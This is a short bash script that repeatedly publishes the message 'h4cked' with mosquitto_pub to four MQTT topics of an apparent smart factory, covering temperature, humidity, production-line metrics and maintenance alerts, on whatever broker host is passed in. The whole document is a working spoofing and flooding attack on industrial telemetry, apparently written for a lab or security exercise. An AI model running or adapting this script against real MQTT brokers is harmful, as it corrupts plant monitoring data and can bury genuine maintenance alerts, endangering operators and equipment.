#!/bin/bash

set -euo pipefail

host=${1:-}
message="h4cked"
topics=( "smart_factory/Section1/environment/temperature" "smart_factory/Section1/environment/humidity" "smart_factory/Section2/Packing/ProductionLine001/metrics" "smart_factory/maintenance/alerts" )

if [[ -z "$host" ]]; then
        echo "Usage: $0 <host>" >&2
        exit 1
fi

while true
do
        for topic in ${topics[@]}
        do
                mosquitto_pub -t "$topic" -m "$message"  -h "$host"
        done
        sleep 2
done
